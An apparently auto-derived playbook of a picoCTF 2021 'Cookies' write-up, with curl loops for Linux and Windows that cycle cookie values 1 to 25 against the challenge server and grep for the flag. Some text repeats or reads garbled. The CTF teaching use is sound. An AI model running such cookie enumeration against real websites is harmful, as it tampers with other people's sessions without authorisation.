# Cookies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E3F8D5B6C71142F2`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2021/Web_Exploitation/Cookies.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Web_Exploitation/Cookies.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** easy

## Description

Challenge link: https://learn.cylabacademy.org/library/173 As the challenge name indicates we should keep an eye out for cookies here. There probably are more ways to solve this challenge, but here are two solutions.

## Concept

Challenge link: https://learn.cylabacademy.org/library/173 As the challenge name indicates we should keep an eye out for cookies here. There probably are more ways to solve this challenge, but here are two solutions.

## Objective

Reproduce the documented solution for Cookies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Curl Solution
- Curl Solution (command 2)

## Tools

curl

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/173 As the challenge name indicates we should keep an eye out for cookies here. There probably are more ways to solve this challenge, but here are two solutions.

**Expected:** Level: Easy
Points: 40
Tags: picoCTF 2021, Web Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: MADSTACKS

Description:
Who doesn't love cookies? Try to figure out the best one. 

http://mercury.picoctf.net:27177/

Hints:
(None)

### exploitation: Curl Solution

If we don't want to manually edit the cookie value we can enumerate the cookie values in a semi-scripted way and then use curl to retreive the web site and grep for the flag. In Linux The Windows syntax is slightly similar Here Grep for Windows and curl for Windows was used. For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Cookies]
└─$ for c in $(seq 1 25); do curl -s --cookie "name=$c" http://mercury.picoctf.net:27177/check | grep picoCTF ; done
            Flag: <REDACTED_FLAG>
```

### exploitation: Curl Solution (command 2)

If we don't want to manually edit the cookie value we can enumerate the cookie values in a semi-scripted way and then use curl to retreive the web site and grep for the flag. In Linux The Windows syntax is slightly similar Here Grep for Windows and curl for Windows was used. For additional information, please see the references below.

Documented artifact:
Z:\CTFs\picoCTF\picoCTF_2021\Web_Exploitation\Cookies>for /L %c in (1,1,25) do curl -s --cookie "name=%c" http://mercury.picoctf.net:27177/check | grep picoCTF
            Flag: <REDACTED_FLAG>

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2021/Web_Exploitation/Cookies.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Web_Exploitation/Cookies.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
